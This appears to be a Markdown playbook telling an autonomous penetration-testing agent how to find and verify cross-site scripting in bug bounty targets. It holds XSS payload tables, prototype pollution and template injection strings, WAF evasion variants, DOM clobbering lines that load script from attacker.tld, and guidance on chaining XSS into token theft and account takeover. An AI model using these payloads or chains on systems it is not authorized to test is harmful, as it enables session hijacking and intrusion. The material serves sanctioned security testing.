---
name: xss
description: Cross-Site Scripting (XSS) testing covering reflected, stored, DOM-based, CSP bypasses, prototype pollution, CSTI, and browser validation
class: xss
recipe: xss
tier: core
display_name: XSS (Cross-Site Scripting - Reflected, Stored, DOM)
cwe:
- 79
- 80
- 83
- 87
keywords:
- xss
- cross-site scripting
- cross site scripting
- stored xss
- reflected xss
- dom xss
- script injection
closure: every reflection context and DOM sink shows contextual encoding or a named sanitizer on all attacker-reachable paths, or execution is proven
---
# Cross-Site Scripting (XSS) Specialist Playbook

Cross-Site Scripting occurs when an application receives untrusted input and includes it in a web page or client-side execution context without proper validation or contextual escaping. On modern bug bounty platforms (HackerOne, Bugcrowd, YesWeHack), trivial reflected XSS on static pages is increasingly rare due to browser defenses and modern web frameworks. High-paying XSS bounties today focus on **DOM XSS in Single-Page Applications (React, Vue, Next.js), Client-Side Prototype Pollution (CSPP), insecure postMessage messaging, Client-Side Template Injection (CSTI), Mutation XSS (mXSS), and stored XSS in multi-tenant collaborative SaaS features**.

As an autonomous penetration testing agent, your objective is to prove uncontrolled client-side script execution or high-impact DOM manipulation with deterministic, observable evidence in a real browser session—while eliminating false positives from harmless reflections or CSP-blocked scripts.

---

## Core Rules for the Agent

0. **A `<script>` Inserted via `innerHTML` NEVER Executes — do not file it, and never use node count as an oracle.**
   Measured in Chromium 159 on 2026-11-27: injecting `<script>window.__metis_xss=1</script>` through an `innerHTML` sink
   produces `window.__metis_xss === undefined` **and** a script node present in the DOM. The node exists, a regex matches
   it, and nothing ran. This is the single most common false negative in automated XSS checks, and it is why every row
   in `payloads/xss_ladders` asserts the flag rather than the markup:
   - WRONG oracle: `sink.querySelectorAll('script').length > 0`
   - RIGHT oracle: `String(window.__metis_xss) === '1'` or `document.title === 'PWNED'`
   The one exception is an element handler (`onerror`, `onload`, `onfocus`): those *do* fire through `innerHTML`, which
   is why the ladders use `<img src=x onerror=…>` and not `<script>`.

1. **Never Rely on Unverified `alert(1)` in Headless Mode**:
   Headless Chromium (`agent_browser`) automatically dismisses modal dialogs (`alert`, `confirm`, `prompt`). A payload executing `alert(1)` will produce no visible state change and will fail validation. You MUST use DOM-observable side effects:
   - `document.title = 'METIS_XSS_VERIFIED'`
   - `window.__metis_xss = 1`
   - `document.body.setAttribute('data-metis-xss', 'confirmed')`
   - `console.log('METIS_XSS_DOM_CONFIRMED')` captured via browser console events.
2. **Distinguish Harmless HTML Reflection from Executable Script Context**:
   Reflecting `<tag>` characters is merely HTML injection unless the browser parser interprets and executes active JavaScript or event handlers (`onload`, `onerror`, `onfocus`, `ontoggle`). Always prove actual JavaScript execution in `agent_browser` or document the exact security barrier (such as strict CSP or sanitized innerText) blocking execution.
3. **Capture Dual-Session Evidence for Stored XSS**:
   For Stored XSS, proving execution requires two distinct sessions:
   - **Session A (Attacker)**: Injects and persists the payload via Caido `repeat_request`.
   - **Session B (Victim)**: Navigates to the rendered resource in `agent_browser` and observes DOM execution without having performed the injection.
4. **Document CSP State Honestly**:
   Always inspect the `Content-Security-Policy` header. If script execution is completely blocked by a strict nonce-based or hash-based CSP, do NOT report Critical/High XSS. Instead, evaluate CSP bypass vectors (JSONP endpoints, unsafe-inline fallback, base-uri injection) or report HTML Injection / Content Spoofing with appropriate severity.
5. **Capture Caido HTTP Exchange IDs**:
   Attach the Caido `request_id`s for the baseline and injection requests in `http_exchange_ids` when filing `create_vulnerability_report`.

---

## 1. Modern Syntactic Contexts & Non-Destructive Probes

Always determine the exact injection context before crafting payloads:

| Syntactic Context | Context Marker | Characters to Break Out | Minimal Non-Destructive Verification Payload |
| :--- | :--- | :--- | :--- |
| **HTML Body** | `<div>USER_INPUT</div>` | `< >` | `<svg onload=document.title='METIS_XSS_VERIFIED'>`<br>`<img src=x onerror=document.title='METIS_XSS_VERIFIED'>` |
| **Quoted Attribute** | `<input value="USER_INPUT">` | `" ' >` | `" autofocus onfocus="document.title='METIS_XSS_VERIFIED'`<br>`" onmouseover="document.title='METIS_XSS_VERIFIED'` |
| **URL / Href Attribute**| `<a href="USER_INPUT">` | None (if scheme parsed) | `javascript:document.title='METIS_XSS_VERIFIED'`<br>`javascript:void(document.title='METIS_XSS_VERIFIED')` |
| **Inline Script String**| `<script>var a='USER_INPUT';</script>` | `' " \ </script>` | `';document.title='METIS_XSS_VERIFIED';//`<br>`</script><svg onload=document.title='METIS_XSS_VERIFIED'>` |
| **Template Literal** | ``var a = `Hello ${USER_INPUT}`;`` | `${ } \` | `${document.title='METIS_XSS_VERIFIED'}` |
| **JSON in Script Tag** | `<script type="application/json">` | `</script>` | `</script><svg onload=document.title='METIS_XSS_VERIFIED'>` |
| **React / Next.js JSX** | `<a href={userInput}>` | None | `javascript:document.title='METIS_XSS_VERIFIED'` (in untrusted `href`/`src`) |

---

## 2. Modern Bug Bounty XSS Vectors

### 1. DOM-Based XSS in Single-Page Applications (React, Next.js, Vue)
Modern applications handle routing and state on the client side:
- **Tainted Sources**: `location.search`, `location.hash`, `location.pathname`, `document.referrer`, `window.name`, `sessionStorage`, `localStorage`.
- **Execution Sinks**: `element.innerHTML`, `element.outerHTML`, `document.write()`, `window.location.href`, `eval()`, `setTimeout(string)`, `dangerouslySetInnerHTML`, `v-html`.
- **Client-Side Path Traversal (CSPT) to DOM XSS**:
  When frontend code constructs dynamic API calls using URL segments:
  ```javascript
  const slug = location.pathname.split('/')[2];
  fetch('/api/content/' + slug).then(r => r.json()).then(data => {
      document.getElementById('view').innerHTML = data.html;
  });
  ```
  Traversing the path (`/view/..%2f..%2fapi%2fuser%2fprofile`) can cause the fetch to load an attacker-controlled endpoint or open redirect that returns malicious HTML into the `innerHTML` sink.

### 2. Client-Side Prototype Pollution (CSPP) to DOM XSS
When frontend JavaScript parses query parameters, hash fragments, or JSON objects recursively into global objects:
1. **Probe Injection**:
   - `?__proto__[src]=data:text/javascript,document.title='METIS_XSS_VERIFIED'`
   - `?__proto__[url]=javascript:document.title='METIS_XSS_VERIFIED'`
   - `?constructor[prototype][innerHTML]=<svg onload=document.title='METIS_XSS_VERIFIED'>`
2. **Gadget Chains**:
   - jQuery `< 3.4.0`: Object prototype pollution in `$.extend(true, {}, ...)` alters default options in `$.getScript` or HTML manipulation sinks.
   - Lodash `< 4.17.12`: `template` options pollution.
   - Script-loading gadgets: polluting `src`, `url`, or `nonce` properties on dynamic script tag builders.

### 3. Insecure `postMessage` Handlers & Origin Bypass Regex
Modern SaaS platforms communicate across frames and integrations via `window.postMessage`:
1. **Missing Origin Verification**:
   - An event listener `window.addEventListener('message', (event) => { eval(event.data); })` that never checks `event.origin`.
2. **Flawed Origin Regular Expressions**:
   - Regex: `/https:\/\/app\.target\.com/` $\rightarrow$ Bypassed by `https://app.target.com.attacker.com` or `https://app.target.com:attacker.com`.
   - String check: `event.origin.endsWith('target.com')` $\rightarrow$ Bypassed by `https://not-target.com`.
   - Index check: `event.origin.indexOf('target.com') !== -1` $\rightarrow$ Bypassed by `https://target.com.attacker.com`.
3. **Exploitation via Iframe Embed**:
   In `agent_browser`, host or navigate to an iframe that sends crafted messages to the target window:
   ```javascript
   targetWindow.postMessage({ type: 'LOAD_CONTENT', payload: '<svg onload=document.title="METIS_XSS_VERIFIED">' }, '*');
   ```

### 4. Client-Side Template Injection (CSTI)
Occurs when frontend frameworks (Vue.js, Alpine.js, AngularJS) scan server-rendered HTML for template directives:
- When server-side templates render user input into an HTML body that is subsequently mounted by Vue or Alpine:
  - **Vue.js**: `{{_c.constructor('document.title="METIS_XSS_VERIFIED"')()}}`
  - **AngularJS v1.x**: `{{constructor.constructor('document.title="METIS_XSS_VERIFIED"')()}}`
  - **Alpine.js**: `<div x-data="{}" x-init="document.title='METIS_XSS_VERIFIED'">`

### 5. Mutation XSS (mXSS), Sanitizer Footguns & Parser Differentials
Modern sanitizers parse markup separately from the victim browser's live HTML5 tree builder. When browsers insert sanitized markup into the live DOM, parser quirks or namespace transitions re-mutate elements:
- **MathML / SVG Namespace Switch**:
  ```html
  <math><mtext><table><mglyph><style><img src=x onerror=document.title='METIS_XSS_VERIFIED'></style>
  ```
- **Form Association / Foreign Object**:
  ```html
  <svg><foreignObject><div><style><a><style><img src=x onerror=document.title='METIS_XSS_VERIFIED'>
  ```
- **Sanitizer Config & Server-vs-Browser Differentials**: Check DOMPurify configurations (`ADD_TAGS`, `ADD_ATTR`, custom `uponSanitizeElement` / `afterSanitizeAttributes` hooks, `WHOLE_DOCUMENT`), and server-side sanitizers (`bleach`, `nh3`, `bluemonday`, `Jsoup`, `sanitize-html`/`jsdom`) whose DOM serializer produces trees re-parsed differently by live Chromium Blink.

### 6. Rich-Text Editors, Markdown ASTs & Diagram Renderers
Applications built on React/Vue often avoid raw HTML inputs yet remain vulnerable inside rich-text and diagram pipelines:
- **ProseMirror / TipTap JSON Schema Type Confusion**: If backend APIs persist raw editor JSON ASTs without strict schema validation, inspect `DOMSerializer` specs for array/object values inside attribute slots or URI scheme validation bypasses in link marks.
- **Lexical / Slate / Quill Paste Transformers**: Inspect clipboard `paste` handlers (`$generateNodesFromDOM`) when importing external HTML markup before node sanitization.
- **Mermaid & KaTeX**: Test flowchart node `htmlLabels` inside Mermaid blocks when `securityLevel` is not `'strict'`, and check whether raw KaTeX/Markdown outputs pass into `dangerouslySetInnerHTML`.

### 7. DOM Clobbering & Bundler Runtime Gadgets (Webpack / Vite / Rollup)
When HTML sanitization or CSP blocks inline scripts cleanly, check whether scriptless tags with `id` or `name` attributes can clobber global properties or bundler runtime lookups:
- **Vite / Rollup / Webpack `currentScript` Shadowing**: Tags such as `<img name="currentScript" src="https://attacker.tld/evil.js">` shadow `document.currentScript` when `currentScript` is read dynamically to resolve lazy chunk base URLs (`CVE-2024-45812` / `CVE-2024-43788`).
- **Global Config Shadowing**: `<a id=config><a id=config name=apiUrl href="https://attacker.tld/">` shadows `window.config.apiUrl` prior to dynamic `script` or `fetch` resolution.

### 8. Modern CSP & Trusted Types Bypasses (`importmap`, `<base>`, Cloud Storage)
- **Missing `base-uri` + `<base href>`**: When `script-src` relies on `'strict-dynamic'` or nonces without `base-uri`, injecting `<base href="https://attacker.tld/">` redirects relative `<script src="/assets/...">` or ES module imports.
- **`<script type="importmap">`**: If HTML injection occurs before ES module execution on pages with `'self'`/`unsafe-inline` gaps, an injected import map remaps bare module specifiers (`import "lodash"`) to attacker-hosted modules.
- **Cloud Storage Presigned URL Overrides**: On S3/GCS presigned file download links containing uploaded SVGs/HTML/XML, test appending `?response-content-type=text/html&response-content-disposition=inline`.

---

## 3. Autonomous Metis Tool Orchestration for XSS

### Step 1: Pre-Navigation CDP Tracing & Source Map Disk Extraction
Never rely solely on post-load `agent-browser eval` hooks — boot-time DOM sinks, `fetch()` calls, and `addEventListener("message")` registrations finish executing before post-load `eval` runs!
1. Run **pre-navigation CDP tracing** via `exec_command`:
   ```bash
   metis-dom-tracer "https://target.com/app?q=metis7x" --canary metis7x --header "Cookie: session=..."
   ```
   - Injects instrumentation via `Page.addScriptToEvaluateOnNewDocument` *before* the first script line runs.
   - Enumerates `window` message listeners via CDP `DOMDebugger.getEventListeners`.
   - Uses an ES6 `Proxy` on `MessageEvent.prototype.data` to discover expected JSON keys (`data.action`, `data.payload.html`) inside minified listeners.
   - Parses the active `Content-Security-Policy` header for weaknesses (`missing_base_uri`, `strict_dynamic_gadget_surface`, `unsafe_eval_present`).
2. Call `discover_api_surface(max_js_files=50, probe_source_maps=True)` and `harvest_source_maps(script_url=...)`:
   - Extracts framework sinks (`dangerouslySetInnerHTML`, `v-html`, `bypassSecurityTrust*`), CSPT fetch interpolations (`cspt_fetch_interpolation`), and `postmessage_handlers`.
   - Automatically unpacks first-party source maps to `/workspace/.metis/sourcemaps/<host>/` so you can run `rg` and `ast-grep` (`sg`) directly over the unminified TypeScript/React source tree!

### Step 2: Context-Aware Parameter & Blind XSS Probing
1. Use `repeat_request` or custom Python scripts in `/workspace`: `compute_response_diff` automatically classifies syntactic reflection contexts (`reflection_contexts`: `script_json_or_config_block`, `inline_script_string`, `url_attribute`, `html_text_node`) and reports `surviving_special_chars`.
2. For **Blind XSS** (admin/support portals, headers, webhook names): call `configure_callback_endpoint(injection_point="POST /api/tickets -> body.subject", request_id=...)` and plant inline telemetry (`blind_xss_telemetry.telemetry_fetch_expression`) so callbacks capture `location.origin`, `location.href`, and `document.title` as proof of JS execution.

### Step 3: WAF Evasion & Payload Mutation
If a WAF returns `blocked_by_waf: true` or a `403 Forbidden` response:
1. Craft context-specific evasion variants in your custom scripts (HTML entities, event handlers `onloadstart`, string decoding `String.fromCharCode`).
2. Replay variants using:
   - **Alternative Delimiters**: `<svg/onload=...>`, `<svg	onload=...>`
   - **Entity / Unicode Encoding in Attributes**: `" onfocus="&#x64;&#x6f;&#x63;&#x75;&#x6d;&#x65;&#x6e;&#x74;...`
   - **Parentheses-Free Execution**: `<svg onload="window['document']['title']='METIS_XSS_VERIFIED'">`
   - **Zonal Transmutation**: Use `repeat_request(request_id, modifications={"transmute_zone": "multipart"})` to bypass JSON body WAF inspection rules.

### Step 4: Browser Execution & Validator Verification
Never conclude XSS solely from viewing reflection in raw HTTP responses:
1. Open the injected URL or perform the trigger action in `agent_browser` (`--session <agent_name>`) and confirm observable DOM side effects (`document.title === 'METIS_XSS_VERIFIED'` or `window.__metis_xss`).
2. **Validator (`role="validation"`) Note**: When independently reproducing a pure DOM or `postMessage` XSS in `agent-browser`, include a fresh cache-busting parameter (e.g. `&_verify=1`) so Caido captures a distinct `http_exchange_id` not matching the finder's exchange IDs, or record explicit `source_trace_confirmed=True` with your full reproduction trace summary.

---

## 4. Exploitation & High-Impact Chaining

On bug bounty platforms, an XSS report that merely changes `document.title` is often triaged as Medium. To achieve High or Critical bounty awards, demonstrate how the XSS primitive chains into core business impact:

1. **XSS to Account Takeover (Session Hijacking & Token Theft)**:
   - If session tokens or JWTs are stored in `localStorage`, `sessionStorage`, or non-`HttpOnly` cookies, show that the script can access them.
2. **XSS to One-Click CSRF / State Mutation**:
   - Because XSS executes within the victim's authenticated origin, it can read anti-CSRF tokens directly from the DOM or meta tags and execute state-changing API calls (e.g. `fetch('/api/v1/user/email', { method: 'POST', body: JSON.stringify({ email: 'attacker@metis.local' }) })`).
3. **CSPT + XSS Chaining**:
   - Use `synthesize_attack_chains()` to link a `cspt_sink` with an unauthenticated JSON endpoint to turn a harmless API reflection into persistent DOM XSS.

---

## 5. Verification Checklist Before Reporting

Before calling `create_vulnerability_report`, ensure your proof meets the highest evidentiary standard for bug bounty platforms:

- [ ] **DOM Execution Verified**: Script execution must be observed in `agent_browser` (`document.title='METIS_XSS_VERIFIED'` or console log), not merely string reflection.
- [ ] **Exact Context & Sink Specified**: Document the exact sink (`element.innerHTML`, `postMessage`, `dangerouslySetInnerHTML`, `location.href`).
- [ ] **CSP Status Evaluated**:
  - Document the presence or absence of `Content-Security-Policy`.
  - If CSP is present, prove that the payload successfully executed or bypassed it (e.g. via existing script gadget, JSONP, or unsafe-inline).
- [ ] **Dual-Principal Evidence (for Stored XSS)**: Provide the injection request from Attacker and the rendering request/DOM snapshot from Victim.
- [ ] **HTTP Exchange IDs**: Attach Caido exchange IDs (`http_exchange_ids=[...]`).
- [ ] **CWE Tagging**:
  - Cross-Site Scripting (XSS): Set `cwe="CWE-79"`.
